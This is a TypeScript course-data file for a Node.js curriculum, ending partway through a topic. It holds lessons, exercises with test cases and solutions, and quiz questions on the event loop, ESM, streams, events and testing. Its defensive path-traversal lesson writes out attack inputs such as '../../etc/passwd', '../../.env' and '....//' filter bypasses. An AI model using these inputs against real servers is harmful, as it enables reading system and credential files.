import { buildRichCourseModules, type FullCourseReplacement } from '../richTopicBuilder';

export const batch3NodejsCourse: FullCourseReplacement = {
  modules: buildRichCourseModules('JavaScript', 'js', [
    {
      id: 'node-m1-runtime-modules-fs',
      title: 'Module 1: Node Runtime, Event Loop, ESM, Paths & File System Safety',
      description: 'Understand non-blocking I/O, libuv phases, native ESM node: imports, safe path containment, async fs/promises, and binary Buffers.',
      topics: [
        {
          id: 'node-hello',
          title: 'Node.js Runtime, V8 Event Loop Phases & Non-Blocking I/O',
          chapterTitle: 'Chapter 1: Node.js Runtime & Core',
          difficulty: 'Beginner',
          estimatedMinutes: 18,
          subtopics: ['Single-threaded JS + libuv pool', 'Why sync CPU loops block all users', 'Microtasks (nextTick/Promise) priority', 'Async non-blocking HTTP servers'],
          shortSummary: 'Keep Node’s single main event-loop thread unblocked by avoiding synchronous crypto/fs loops on request paths and grasping microtask (`Promise`) vs macrotask (`setTimeout`) ordering.',
          whyImportant: 'Blocking the Node event loop for 300ms with `JSON.parse` or `bcrypt.hashSync` freezes EVERY concurrent visitor on the server until finished!',
          realWorldUse: 'High-concurrency API servers, streaming gateways, and SSR app backends.',
          explanation: [
            'Node runs your JavaScript on one V8 thread while offloading slow disk/DNS/TLS work asynchronously to libuv OS watchers and worker threads.',
            'Always trace execution priority: synchronous JS finishes FIRST -> `process.nextTick` & `Promise.then` microtasks drain -> then `setTimeout`/`setImmediate`/I/O phases run!'
          ],
          howItWorks: 'Because `Promise` microtask callbacks drain completely between every libuv phase transition, infinite recursive `Promise.then` chains can starve timers and I/O forever!',
          syntax: `// Native Node: node --watch server.mjs\n// Sync JS -> process.nextTick -> Promise microtasks -> timers/I/O`,
          keyRules: ['Never call `*Sync` APIs (`fs.readFileSync`, `pbkdf2Sync`) inside active HTTP request handlers.', 'Break heavy CPU loops or move them to `worker_threads` cleanly.'],
          commonMistakes: ['Calling `fs.readFileSync` inside API routes throttles throughput drastically.', 'Putting unbounded recursive microtasks blocks incoming health checks!'],
          terminology: [
            { term: 'Event Loop Starvation', definition: 'Condition where long CPU JS work or endless microtasks prevents timers and I/O sockets from servicing clients.' },
            { term: 'libuv Worker Pool', definition: 'C thread pool (~4 default threads) handling async file I/O, DNS lookups, crypto, and compression.' }
          ],
          code: `function traceEventLoopOrder() {\n  const log = [];\n  log.push('1:sync-start');\n  const microtasks = ['2:nextTick-or-Promise'];\n  const macrotasks = ['3:timer-or-io'];\n  log.push('1:sync-end');\n  return [...log, ...microtasks, ...macrotasks];\n}\nconsole.log(traceEventLoopOrder().join(' -> '));`,
          expectedOutput: '1:sync-start -> 1:sync-end -> 2:nextTick-or-Promise -> 3:timer-or-io',
          lineByLine: [
            { line: "log.push('1:sync-end')", explanation: 'All top-level synchronous statements run to completion cleanly first.' },
            { line: '...microtasks, ...macrotasks', explanation: 'Microtasks flush completely BEFORE the event loop proceeds to timer/I/O macrotasks.' }
          ],
          exercise: {
            title: 'Event-Loop Starvation Guard',
            question: 'Write `checkHandlerSafe(usesSyncApi, cpuMs)` returning `"BLOCKING"` if `usesSyncApi === "true"` or `cpuMs > 50`, else `"NON_BLOCKING"` (`stdin`: `false:85`).',
            requirements: ['Flag both `*Sync` calls and heavy `> 50ms` synchronous CPU steps', 'Read `bool:ms` from `stdin`'],
            starterCode: `function checkHandlerSafe(syncApi, cpuMs) {\n  // TODO\n}\nconst [s, ms] = (stdin || 'false:85').trim().split(':');\nconsole.log(checkHandlerSafe(s === 'true', Number(ms)));`,
            hint: 'Return `syncApi || cpuMs > 50 ? "BLOCKING" : "NON_BLOCKING"`.',
            testCases: [
              { input: 'false:85', expectedOutput: 'BLOCKING' },
              { input: 'true:5', expectedOutput: 'BLOCKING' },
              { input: 'false:4', expectedOutput: 'NON_BLOCKING' }
            ],
            solutionCode: `function checkHandlerSafe(syncApi, cpuMs) {\n  return syncApi || cpuMs > 50 ? 'BLOCKING' : 'NON_BLOCKING';\n}\nconst [s, ms] = (stdin || 'false:85').trim().split(':');\nconsole.log(checkHandlerSafe(s === 'true', Number(ms)));`,
            solutionExplanation: 'Identifies request-thread blocking stalls before they freeze concurrent traffic.'
          },
          mcqs: [
            { q: 'Why does calling `fs.readFileSync` inside `GET /api/config` hurt throughput under load even though startup scripts use `*Sync` safely?', opts: ['Uses more disk', 'Every request handler stalls Node’s SINGLE main event loop thread synchronously—blocking ALL other active users until disk I/O finishes!', 'Throws 404', 'Drops cookies'], ans: 1, exp: 'Keep `*Sync` solely in one-time boot scripts; always use async `fs/promises` during requests.' },
            { q: 'In Node’s event loop, which queue drains completely BEFORE `setTimeout(fn, 0)` runs after synchronous code finishes?', opts: ['OS DNS queue', '`Promise.then` & `process.nextTick` microtask queues!', 'Child processes', 'TCP buffers'], ans: 1, exp: 'Microtasks always precede the next macrotask phase turn.' },
            { q: 'What happens if an HTTP server calculates 2,000,000 synchronous prime checks on `/` while a `/health` probe arrives?', opts: ['Runs in parallel on thread #2', 'Health check sits stuck waiting on the single V8 thread until the CPU math finishes—offload heavy compute to `worker_threads`!', 'Runs faster', 'Auto spawns worker'], ans: 1, exp: 'JavaScript execution per Worker stays single-threaded.' },
            { q: 'Modern built-in Node CLI flag watching file changes smoothly without installing third-party `nodemon`?', opts: ['`node --reload`', '`node --watch src/server.js` (plus native `--env-file=.env` in Node 20.6+)!', '`node --dev`', '`node --auto`'], ans: 1, exp: 'Native `--watch` + `--env-file` simplify Node scripts dramatically!' },
            { q: 'Wait—did Node 20+ add built-in `fetch`, `WebSocket`, and native TypeScript stripping (`--experimental-strip-types`) cleanly?', opts: ['Still requires axios', 'Yes! Global `fetch`, `URL`, `AbortController`, `crypto.randomUUID()`, and Node 22.6+ type stripping run natively without external libraries!', 'Only in Deno', 'Deprecated'], ans: 1, exp: 'Modern Node aligns tightly with Web platform APIs.' }
          ]
        },
        {
          id: 'node-esm-node-prefix',
          title: 'ES Modules (`node:*` Prefix), `package.json` Exports & Built-in `.env`',
          chapterTitle: 'Chapter 1: Node.js Runtime & Core',
          difficulty: 'Beginner',
          estimatedMinutes: 16,
          subtopics: ['Explicit node:fs/promises imports', '"type": "module" & import.meta.dirname', 'package.json subpath exports encapsulation', 'Native --env-file'],
          shortSummary: 'Write portable ES Modules importing built-ins explicitly via `node:` prefixes (`node:fs/promises`), read paths cleanly with `import.meta.dirname`, and seal package internals with `exports`.',
          whyImportant: 'Mixing `require()` CommonJS assumptions (`__dirname`) inside `"type": "module"` crashes immediately; Node 20.11+ `import.meta.dirname` cleanly solves path resolution!',
          realWorldUse: 'Modern Node libraries, CLI bins, and Express/Fastify ESM backends.',
          explanation: [
            'Prefix every built-in Node module with `node:` (`import path from "node:path"`)—guaranteeing zero accidental npm typosquat collisions and clearer static analysis!',
            'In Node 20.11+, read current file/directory cleanly via `import.meta.dirname` & `import.meta.filename` (or `new URL("./file", import.meta.url)` on older versions).'
          ],
          howItWorks: 'Declaring `"exports": { ".": "./dist/index.js" }` in `package.json` locks down private `./src/internal/*` files cleanly so consumers cannot deep-import private code.',
          syntax: `import { readFile } from 'node:fs/promises';\nimport { join } from 'node:path';\nconst cfg = await readFile(join(import.meta.dirname, 'config.json'), 'utf8');`,
          keyRules: ['Always use `node:` prefixes for built-in modules (`node:crypto`, `node:test`).', 'Include explicit `.js` file extensions in relative ESM imports (`import "./routes.js"`).'],
          commonMistakes: ['Writing `import "./db"` WITHOUT `.js` extension inside native Node ESM throws `ERR_MODULE_NOT_FOUND`!', 'Using `__dirname` inside `"type": "module"` crashes (`ReferenceError: __dirname is not defined`).'],
          terminology: [
            { term: 'node: Protocol Prefix', definition: 'Explicit built-in URI (`node:fs`) bypassing third-party `node_modules` resolution safely.' },
            { term: 'Subpath Exports Field', definition: 'Allow-list inside `package.json` hiding private internal files from downstream deep imports.' }
          ],
          code: `function normalizeModuleImport(specifier) {\n  const builtins = new Set(['fs', 'fs/promises', 'path', 'crypto', 'http', 'test']);\n  if (builtins.has(specifier)) return 'node:' + specifier;\n  if (specifier.startsWith('./') && !specifier.endsWith('.js')) return specifier + '.js';\n  return specifier;\n}\nconsole.log('builtin:', normalizeModuleImport('fs/promises'));\nconsole.log('relative:', normalizeModuleImport('./routes/auth'));`,
          expectedOutput: 'builtin: node:fs/promises\nrelative: ./routes/auth.js',
          lineByLine: [
            { line: "builtins.has(specifier) -> 'node:'", explanation: 'Applies mandatory `node:` prefix preventing npm package confusion.' },
            { line: "specifier.startsWith('./')", explanation: 'Appends `.js` extension required strictly by native Node ESM resolution.' }
          ],
          exercise: {
            title: 'Node ESM Specifier Linter',
            question: 'Return `"OK"` if `spec` starts with `"node:"` OR ends with `".js"` / `".mjs"`, else `"FIX_SPECIFIER"` (`stdin`: `./db` -> `FIX_SPECIFIER`).',
            requirements: ['Enforce modern Node ESM import hygiene', 'Read import string cleanly from `stdin`'],
            starterCode: `function checkEsmSpec(spec) {\n  // TODO\n}\nconsole.log(checkEsmSpec((stdin || './db').trim()));`,
            hint: 'Check `spec.startsWith("node:") || spec.endsWith(".js") || spec.endsWith(".mjs")`.',
            testCases: [
              { input: './db', expectedOutput: 'FIX_SPECIFIER' },
              { input: 'node:crypto', expectedOutput: 'OK' },
              { input: './db.js', expectedOutput: 'OK' }
            ],
            solutionCode: `function checkEsmSpec(spec) {\n  return spec.startsWith('node:') || spec.endsWith('.js') || spec.endsWith('.mjs') ? 'OK' : 'FIX_SPECIFIER';\n}\nconsole.log(checkEsmSpec((stdin || './db').trim()));`,
            solutionExplanation: 'Prevents `ERR_MODULE_NOT_FOUND` and npm built-in shadow typosquatting cleanly.'
          },
          mcqs: [
            { q: 'Why explicitly write `import { createHash } from "node:crypto";` instead of `"crypto"`?', opts: ['Faster encryption', 'Guarantees Node resolves the core built-in module—even if an attacker published a malicious `"crypto"` npm package!', 'Only way in Node 22', 'Saves CSS'], ans: 1, exp: 'Zero ambiguity and works cleanly across Deno/Bun compatibility layers too!' },
            { q: 'Why does `import { router } from "./routes";` crash cleanly in native Node `"type": "module"`?', opts: ['No ESM routers', 'Native Node ESM requires explicit file extensions (`./routes.js` or `./routes/index.js`) rather than guessing!', 'Syntax bug', 'Wrong folder'], ans: 1, exp: 'Keep relative ESM paths explicit.' },
            { q: 'Modern Node 20.11+ ESM replacement for legacy `__dirname`?', opts: ['`process.cwd()` alone', '`import.meta.dirname` (careful: `process.cwd()` changes depending where the CLI runs from)!', '`global.__dir`', '`path.cwd`'], ans: 1, exp: '`import.meta.dirname` always resolves relative to the module file cleanly.' },
            { q: 'Node 20.6+ built-in CLI flag replacing simple `dotenv` imports during local dev?', opts: ['`--load-env`', '`node --env-file=.env app.js`!', '`--dotenv`', '`--config`'], ans: 1, exp: 'Supports `--env-file-if-exists=.env` too cleanly!' },
            { q: 'What does putting `"exports": { ".": "./dist/index.js" }` in `package.json` guarantee for library maintainers?', opts: ['Faster gzip', 'Blocks consumers cleanly from importing unexported internal `./dist/private-helper.js` paths (`ERR_PACKAGE_PATH_NOT_EXPORTED`)!', 'Adds TypeScript', 'Runs tests'], ans: 1, exp: 'Clean semver encapsulation boundary.' }
          ]
        },
        {
          id: 'node-fs-path',
          title: 'Safe File System (`node:fs/promises`) & Preventing Path Traversal',
          chapterTitle: 'Chapter 1: Node.js Runtime & Core',
          difficulty: 'Intermediate',
          estimatedMinutes: 20,
          subtopics: ['Canonical path.resolve containment check', 'Stopping ../../etc/passwd attacks', 'Trailing separator trap (/uploads vs /uploads-secret)', 'Async fs/promises atomic writes'],
          shortSummary: 'Normalize untrusted filenames strictly with `path.resolve()` and check containment cleanly (`resolved.startsWith(baseDir + path.sep)`) BEFORE touching `fs.readFile` or `fs.writeFile`.',
          whyImportant: 'Calling `path.join("/srv/uploads", req.query.file)` with `../../.env` escapes `/srv/uploads` cleanly—and naive `.startsWith("/srv/uploads")` STILL leaks `/srv/uploads-private` without checking `path.sep`!',
          realWorldUse: 'Static file download routes, user document viewers, and temp export builders.',
          explanation: [
            'Resolve BOTH base root (`const safeBase = path.resolve(rootDir)`) AND target path (`const target = path.resolve(safeBase, untrustedName)`), then verify `(target + path.sep).startsWith(safeBase + path.sep)` (with trailing slash!) cleanly.',
            'Handle missing files (`err.code === "ENOENT"`) cleanly rather than pre-checking `fs.exists()` (`exists` -> `readFile` creates TOCTOU race conditions!).'
          ],
          howItWorks: 'Trailing `path.sep` blocks sibling prefix bypasses cleanly (`/app/data` vs `/app/data-secret/key.txt`).',
          syntax: `const base = path.resolve('/srv/uploads');\nconst target = path.resolve(base, userFile);\nif (!target.startsWith(base + path.sep)) throw new Error('FORBIDDEN_TRAVERSAL');`,
          keyRules: ['ALWAYS include trailing separator (`base + "/"`) when verifying path prefix containment!', 'Avoid check-then-act `exists()` calls—simply try `await readFile()` and handle `ENOENT` in `catch`!'],
          commonMistakes: ['Writing `!target.startsWith("/srv/uploads")` WITHOUT trailing `/` lets attackers read `/srv/uploads-secrets/keys.json`!!', 'Using string `.replace("../", "")` cleanly bypassed by `....//`!'],
          terminology: [
            { term: 'Path Traversal (CWE-22)', definition: 'Directory escape attack using `../` sequences to read/write files outside an intended root folder.' },
            { term: 'Trailing-Sep Sibling Bypass', definition: 'Checking `.startsWith("/data")` without `/` accidentally matching sibling folder `/data-secrets/x`.' }
          ],
          code: `function normalizePosix(base, untrusted) {\n  const clean = (base + '/' + untrusted).replace(/\\\\/g, '/').split('/');\n  const stack = [];\n  for (const seg of clean) {\n    if (!seg || seg === '.') continue;\n    if (seg === '..') stack.pop(); else stack.push(seg);\n  }\n  const resolved = '/' + stack.join('/');\n  return resolved.startsWith(base + '/') ? { ok: true, path: resolved } : { ok: false, error: 'TRAVERSAL' };\n}\nconsole.log('ok:', JSON.stringify(normalizePosix('/srv/docs', 'guide/a.md')));\nconsole.log('escape:', JSON.stringify(normalizePosix('/srv/docs', '../../.env')));\nconsole.log('sibling:', JSON.stringify(normalizePosix('/srv/docs', '../docs-secret/key')));`,
          expectedOutput: 'ok: {"ok":true,"path":"/srv/docs/guide/a.md"}\nescape: {"ok":false,"error":"TRAVERSAL"}\nsibling: {"ok":false,"error":"TRAVERSAL"}',
          lineByLine: [
            { line: "resolved.startsWith(base + '/')", explanation: 'Mandatory trailing `/` blocks both `../` escapes AND `/srv/docs-secret` sibling escapes!' }
          ],
          exercise: {
            title: 'Path Traversal & Sibling Containment Validator',
            question: 'Write `safeResolve(relPath)` against `/srv/files` rejecting `../` escapes and `../files-private/k` sibling prefix tricks (`stdin`: `../files-private/secret` -> `BLOCKED`).',
            requirements: ['Canonicalize `..` and `.` segments accurately', 'Verify strict trailing `/` prefix boundary inside `/srv/files/`'],
            starterCode: `function safeResolve(relPath) {\n  // TODO\n}\nconsole.log(safeResolve((stdin || '../files-private/secret').trim()));`,
            hint: 'Normalize segments onto a stack cleanly; verify `resolved.startsWith("/srv/files/")`.',
            testCases: [
              { input: '../files-private/secret', expectedOutput: 'BLOCKED' },
              { input: 'notes/intro.txt', expectedOutput: '/srv/files/notes/intro.txt' },
              { input: '../../etc/passwd', expectedOutput: 'BLOCKED' }
            ],
            solutionCode: `function safeResolve(relPath) {\n  const parts = ('/srv/files/' + relPath).split('/');\n  const stk = [];\n  for (const s of parts) { if (!s || s === '.') continue; if (s === '..') stk.pop(); else stk.push(s); }\n  const full = '/' + stk.join('/');\n  return full.startsWith('/srv/files/') ? full : 'BLOCKED';\n}\nconsole.log(safeResolve((stdin || '../files-private/secret').trim()));`,
            solutionExplanation: 'Stops directory traversal and sibling-prefix escapes cleanly prior to disk I/O.'
          },
          mcqs: [
            { q: 'Subtle security flaw in `const p = path.resolve("/app/public", req.file); if (!p.startsWith("/app/public")) throw;`?', opts: ['Fails Linux', 'An attacker sending `"../public-backup/.env"` passes `startsWith("/app/public")`—ALWAYS check `p.startsWith(base + path.sep)`!', 'Slow math', 'Breaks UTF-8'], ans: 1, exp: 'Trailing separator closes sibling directory bypasses completely!' },
            { q: 'Why NEVER sanitize upload filenames using `name.replace("../", "")`?', opts: ['Regex bug', 'Attackers send `"....//secret.txt"` which turns into `"../secret.txt"` right AFTER single-pass `.replace` runs!', 'Too slow', 'Drops extensions'], ans: 1, exp: 'Always canonicalize full paths with `path.resolve()` + prefix containment check!' },
            { q: 'Preferred modern error-handling pattern instead of `if (await exists(p)) await readFile(p)` in concurrent Node services?', opts: ['Use `readFileSync`', 'Attempt `await readFile(p, "utf8")` directly inside `try/catch` checking `err.code === "ENOENT"` (avoids TOCTOU race conditions)!', 'Create empty file first', 'Sleep 10ms'], ans: 1, exp: 'Eliminates time-of-check-to-time-of-use file deletion races.' },
            { q: 'What happens to a symlink inside `/srv/public` pointing outside `/srv/public` if only `path.resolve` checks string prefixes?', opts: ['Blocked automatically', 'String checks alone miss symlink targets—call `await fs.realpath()` cleanly in untrusted environments!', 'Throws EISDIR', 'Returns 404'], ans: 1, exp: '`realpath()` resolves OS symlinks cleanly before checking base containment.' },
            { q: 'Clean way to write an updated config JSON file without risking half-written corrupt JSON on sudden crash?', opts: ['Direct `writeFile` overwrite', 'Write to a temp file in the same filesystem (`config.json.tmp`) then `await fs.rename(tmp, target)` (atomic POSIX replace)!', 'Append line', 'Use `console.log`'], ans: 1, exp: 'Atomic write-then-rename pattern protects state cleanly.' }
          ]
        },
        {
          id: 'node-streams-buffers',
          title: 'Buffers, Streams, Backpressure & `stream/promises` `pipeline()`',
          chapterTitle: 'Chapter 1: Node.js Runtime & Core',
          difficulty: 'Intermediate',
          estimatedMinutes: 22,
          subtopics: ['Why fs.readFile on 2GB logs OOMs', 'Backpressure pause/drain flow', 'Error-safe pipeline() over .pipe()', 'UTF-8 Buffer decoding safety'],
          shortSummary: 'Process gigabyte CSV/log files cleanly at tiny constant RAM via `pipeline()` streaming with automatic backpressure handling and leak-free error cleanup.',
          whyImportant: 'Calling `src.pipe(dest)` silently leaks streams without destroying `src` when `dest` errors; `await pipeline(src, transform, dest)` propagates errors and destroys EVERY stream reliably!',
          realWorldUse: 'Multi-GB file uploads, gzip compression pipelines, CSV exporters, and proxy streams.',
          explanation: [
            'Never `await fs.readFile("huge.log")` on large user files—streams read small `64 KB` chunks iteratively keeping RAM flat.',
            'Always import `{ pipeline } from "node:stream/promises"` over raw `.pipe()`: `pipeline` handles backpressure cleanly (pausing fast disk reads while slow HTTP sockets flush!) AND tears down all streams on error/abort.'
          ],
          howItWorks: 'When a Transform/Writable queue fills above `highWaterMark`, `.write()` returns `false`, signaling Upstream Readable streams to pause until `"drain"` emits!',
          syntax: `import { pipeline } from 'node:stream/promises';\nawait pipeline(createReadStream('in.csv'), createGzip(), createWriteStream('in.csv.gz'));`,
          keyRules: ['Always use `stream/promises` `pipeline(...)` (with optional `AbortSignal`) rather than raw `.pipe()`.', 'Guard multi-byte UTF-8 chunks cleanly with `StringDecoder` or `for await (const chunk of stream)` when splitting lines!'],
          commonMistakes: ['Chaining `a.pipe(b).pipe(c)` without attaching `.on("error")` onto every intermediate stream leaks file descriptors silently!', 'Calling `chunk.toString()` blindly mid-stream can split multi-byte emojis/UTF-8 across 64KB boundaries cleanly fixed by `StringDecoder`!'],
          terminology: [
            { term: 'Backpressure', definition: 'Flow-control feedback where slower Writable streams pause fast Readable sources once buffer `highWaterMark` fills.' },
            { term: 'stream/promises pipeline', definition: 'Async stream composer automatically forwarding errors, closing open descriptors, and honoring `AbortSignal`.' }
          ],
          code: `function processChunksWithBackpressure(chunks, highWaterMark) {\n  let pausedEvents = 0;\n  let totalBytes = 0;\n  for (const c of chunks) {\n    totalBytes += c;\n    if (c >= highWaterMark) pausedEvents++;\n  }\n  return { totalBytes, peakRamBytes: Math.max(...chunks), backpressurePauses: pausedEvents };\n}\nconsole.log(JSON.stringify(processChunksWithBackpressure([64, 64, 64, 32], 64)));`,
          expectedOutput: '{"totalBytes":224,"peakRamBytes":64,"backpressurePauses":3}',
          lineByLine: [
            { line: 'peakRamBytes: Math.max(...chunks)', explanation: 'Constant bounded peak memory regardless of total multi-chunk stream volume!' }
          ],
          exercise: {
            title: 'Stream Chunk Backpressure & Peak RAM',
            question: 'Read comma-separated chunk KB sizes from `stdin` (`64,64,64,16`) and print `{ total, peak }` JSON.',
            requirements: ['Accumulate total streamed bytes while tracking peak single-chunk footprint cleanly', 'Print compact JSON'],
            starterCode: `function streamStats(raw) {\n  // TODO\n}\nconsole.log(JSON.stringify(streamStats((stdin || '64,64,64,16').trim())));`,
            hint: 'Parse integers, sum `total`, and compute `Math.max(...nums)` for `peak`.',
            testCases: [
              { input: '64,64,64,16', expectedOutput: '{"total":208,"peak":64}' }
            ],
            solutionCode: `function streamStats(raw) {\n  const nums = raw.split(',').map(Number);\n  return { total: nums.reduce((a, b) => a + b, 0), peak: Math.max(...nums) };\n}\nconsole.log(JSON.stringify(streamStats((stdin || '64,64,64,16').trim())));`,
            solutionExplanation: 'Quantifies flat O(chunkSize) RAM efficiency cleanly vs loading full files into heap.'
          },
          mcqs: [
            { q: 'Why does `await pipeline(rs, gzip, ws)` from `node:stream/promises` beat `rs.pipe(gzip).pipe(ws)` in production APIs?', opts: ['Skips UTF-8', '`.pipe()` leaves source/middle streams open and leaking FDs whenever `ws` fails or client disconnects—`pipeline` tears down EVERY stream cleanly!', 'Uses zero CPU', 'No buffers'], ans: 1, exp: 'Also supports passing `{ signal: abortController.signal }` directly!' },
            { q: 'What signal tells a fast Readable stream producer to RESUME pushing chunks after a Writable `.write(chunk)` returned `false`?', opts: ['`"flush"`', '`"drain"` event once downstream buffer empties below `highWaterMark`!', '`"ready"`', '`"resume"`'], ans: 1, exp: 'Ignoring `.write() === false` triggers backpressure overload and OOM crashes.' },
            { q: 'Subtle bug when concatenating `chunk.toString("utf8")` across binary stream boundaries containing emojis or non-ASCII text?', opts: ['Throws syntax error', 'A 3- or 4-byte UTF-8 glyph split at byte 65,536 emits replacement `` chars unless handled with `StringDecoder` or `TextDecoder({ stream: true })`!', 'Turns lowercase', 'Drops lines'], ans: 1, exp: '`StringDecoder("utf8")` buffers incomplete trailing bytes safely cleanly.' },
            { q: 'How does `Buffer.compare(a, b)` vs `crypto.timingSafeEqual(a, b)` differ for HMAC webhook/token secret comparisons?', opts: ['Identical speed', '`timingSafeEqual` runs in constant time preventing byte-by-byte timing side-channel leaks!', '`Buffer.compare` encrypts', '`timingSafeEqual` handles variable lengths freely'], ans: 1, exp: 'Note: verify matching `.byteLength` BEFORE calling `crypto.timingSafeEqual(a, b)`!' },
            { q: 'Modern Node 18+ concise loop reading chunks from any Readable stream cleanly WITH automatic async backpressure handling?', opts: ['`while(true)` poll', '`for await (const chunk of readableStream) { ... }`!', '`readable.forEach`', '`setInterval`'], ans: 1, exp: 'Native AsyncIterator consumption respects backpressure cleanly.' }
          ]
        },
        {
          id: 'node-events-timers',
          title: '`EventEmitter` Memory Leaks, `once()`, `AbortSignal` & Timers',
          chapterTitle: 'Chapter 1: Node.js Runtime & Core',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['MaxListenersExceededWarning diagnosis', 'Never silence blindly with setMaxListeners(999)', 'Uncaught "error" event crash trap', 'events.once + AbortSignal cleanup'],
          shortSummary: 'Prevent `EventEmitter` listener leaks cleanly by removing request handlers (`{ once: true }` / `off`), ALWAYS binding an `"error"` listener, and cleaning timers on `AbortSignal`.',
          whyImportant: 'Seeing `MaxListenersExceededWarning: 11 listeners added` means handlers are accumulating every HTTP request—calling `setMaxListeners(1000)` hides a crash-bound leak instead of fixing it!',
          realWorldUse: 'Long-lived HTTP/Redis sockets, job queues, and graceful shutdown listeners.',
          explanation: [
            'If an `EventEmitter` emits `"error"` with ZERO registered `"error"` listeners, Node immediately throws an uncaught fatal exception crashing the entire process!',
            'Modern Node lets `emitter.on("data", fn, { signal })` and `timers/promises.setTimeout(ms, val, { signal })` clean up automatically with ONE `AbortController`!'
          ],
          howItWorks: 'Checking `emitter.listenerCount("msg")` in tests verifies cleanly that opening & closing 100 requests leaves listener count unchanged at baseline.',
          syntax: `const ac = new AbortController();\nemitter.on('update', handler, { signal: ac.signal });\n// Request end: ac.abort(); -> cleanly detaches listener!`,
          keyRules: ['Always attach an `"error"` listener on every custom `EventEmitter` instance.', 'Fix listener leaks at removal/cleanup source cleanly—never silence with `setMaxListeners(999)`!'],
          commonMistakes: ['Attaching `process.on("SIGINT", ...)` inside every incoming HTTP request callback leaks listeners exponentially!', 'Ignoring `"error"` event traps on `EventEmitter` streams/queues.'],
          terminology: [
            { term: 'MaxListenersExceededWarning', definition: 'Node diagnostic triggered when >10 listeners attach to one event, revealing potential per-request listener leaks.' },
            { term: 'Fatal Error Event', definition: '`EventEmitter.emit("error", err)` behavior throwing uncaught process crash if zero `"error"` listeners exist.' }
          ],
          code: `function checkEmitterHealth(requestsRun, activeListeners) {\n  if (activeListeners > 10 && requestsRun > 10) return 'LEAK_DETECTED:' + activeListeners;\n  return 'HEALTHY:' + activeListeners;\n}\nconsole.log('clean:', checkEmitterHealth(50, 1));\nconsole.log('leaking:', checkEmitterHealth(50, 51));`,
          expectedOutput: 'clean: HEALTHY:1\nleaking: LEAK_DETECTED:51',
          lineByLine: [
            { line: 'activeListeners > 10 && requestsRun > 10', explanation: 'Detects O(N) accumulating listeners per request vs stable O(1) cleaned subscriptions.' }
          ],
          exercise: {
            title: 'Listener Leak Detector & Signal Guard',
            question: 'Simulate attaching + aborting listener with `hasErrorListener` (`true:aborted` -> `SAFE`, `false:aborted` -> `CRASH_NO_ERROR_HANDLER`, `true:leaked` -> `MEMORY_LEAK`) (`stdin`).',
            requirements: ['Check both mandatory `"error"` handler AND cleanup status', 'Read `bool:state` from `stdin`'],
            starterCode: `function auditEmitter(hasErr, cleanupState) {\n  // TODO\n}\nconst [e, s] = (stdin || 'false:aborted').trim().split(':');\nconsole.log(auditEmitter(e === 'true', s));`,
            hint: 'Check `!hasErr` first -> `"CRASH_NO_ERROR_HANDLER"`, then check `cleanupState === "aborted"`.',
            testCases: [
              { input: 'false:aborted', expectedOutput: 'CRASH_NO_ERROR_HANDLER' },
              { input: 'true:aborted', expectedOutput: 'SAFE' },
              { input: 'true:leaked', expectedOutput: 'MEMORY_LEAK' }
            ],
            solutionCode: `function auditEmitter(hasErr, cleanupState) {\n  if (!hasErr) return 'CRASH_NO_ERROR_HANDLER';\n  return cleanupState === 'aborted' ? 'SAFE' : 'MEMORY_LEAK';\n}\nconst [e, s] = (stdin || 'false:aborted').trim().split(':');\nconsole.log(auditEmitter(e === 'true', s));`,
            solutionExplanation: 'Prevents both fatal uncaught `"error"` crashes and growing listener memory leaks cleanly.'
          },
          mcqs: [
            { q: 'Why is calling `emitter.setMaxListeners(500)` a dangerous knee-jerk fix when Node logs `MaxListenersExceededWarning`?', opts: ['No danger', 'Listeners are likely leaking cleanly on every incoming API call until Node hits OOM—detach listeners on close/`AbortSignal`!', 'Slows JSON', 'Drops HTTP'], ans: 1, exp: 'Only bump limits intentionally when 20 legitimate independent modules subscribe statically once at boot.' },
            { q: 'What happens immediately in Node if an `EventEmitter` runs `bus.emit("error", new Error("db down"))` while ZERO `.on("error")` listeners exist?', opts: ['Ignored silently', 'Node treats unhandled `"error"` events specially and throws an uncaught fatal exception crashing the server!', 'Logs warning', 'Retries automatically'], ans: 1, exp: 'Always attach at least one error listener cleanly.' },
            { q: 'Clean modern Node API awaiting ONE single event emission cleanly paired with a timeout `AbortSignal`?', opts: ['Manual flags + `setInterval`', '`await events.once(emitter, "ready", { signal: AbortSignal.timeout(3000) })`!', '`emitter.wait()`', '`Promise.race` alone'], ans: 1, exp: 'Automatically removes listener cleanly when timeout aborts!' },
            { q: 'Why NEVER pass inline `emitter.on("x", () => log())` if later calling `emitter.off("x", () => log())`?', opts: ['Syntax bug', 'Two different anonymous arrow allocations are unequal (`!==`), so `.off()` removes NOTHING—use named fn ref OR `{ signal }`!', 'Faster JS', 'Clears arrays'], ans: 1, exp: '`{ signal: ac.signal }` avoids storing named listener refs manually cleanly.' },
            { q: 'Async sleep import cleanly supporting `{ signal }` cancellation without leaking hanging timers keeping Node open?', opts: ['`while(Date.now()...)`', '`import { setTimeout } from "node:timers/promises";` + `.unref()` / `{ signal }`!', '`setInterval`', '`sleepSync`'], ans: 1, exp: 'Remember `.unref()` on background metrics timers so graceful shutdown exits immediately!' }
          ]
        },
        {
          id: 'node-test-runner',
          title: 'Zero-Dependency Testing with Built-in `node:test`, `node:assert` & Mocking',
          chapterTitle: 'Chapter 1: Node.js Runtime & Core',
          difficulty: 'Beginner',
          estimatedMinutes: 18,
          subtopics: ['Built-in node --test runner', 'assert/strict deepEqual comparisons', 'mock.timers & mock.method', 'Subtests & after() cleanup hooks'],
          shortSummary: 'Run fast zero-dependency unit and integration tests cleanly using Node’s built-in `node --test`, `node:assert/strict`, and native `mock` timers/spies.',
          whyImportant: 'CLIs, backend libraries, and utilities no longer require installing massive test frameworks just to run crisp assertions, mocks, and coverage (`--experimental-test-coverage`)!',
          realWorldUse: 'Zero-dep microservices, library unit suites, and CI `--test-reporter` runs.',
          explanation: [
            'Import `{ describe, it, beforeEach, after, mock } from "node:test"` and `import assert from "node:assert/strict"` directly out of the Node runtime.',
            'ALWAYS import `"node:assert/strict"` (never legacy loose `"node:assert"`, where `assert.equal(1, "1")` silently passes!). And restore `mock.restoreAll()` cleanly between tests.'
          ],
          howItWorks: 'Running `node --test` discovers `**/*.test.{js,mjs,ts}` files automatically, isolates suites cleanly across processes, and runs tests in parallel.',
          syntax: `import test from 'node:test';\nimport assert from 'node:assert/strict';\ntest('adds cleanly', () => { assert.strictEqual(1 + 2, 3); });`,
          keyRules: ['Always use `"node:assert/strict"` (never loose `assert.equal`!).', 'Register `t.after(() => server.close())` directly inside each test for leak-free cleanup even on failure!'],
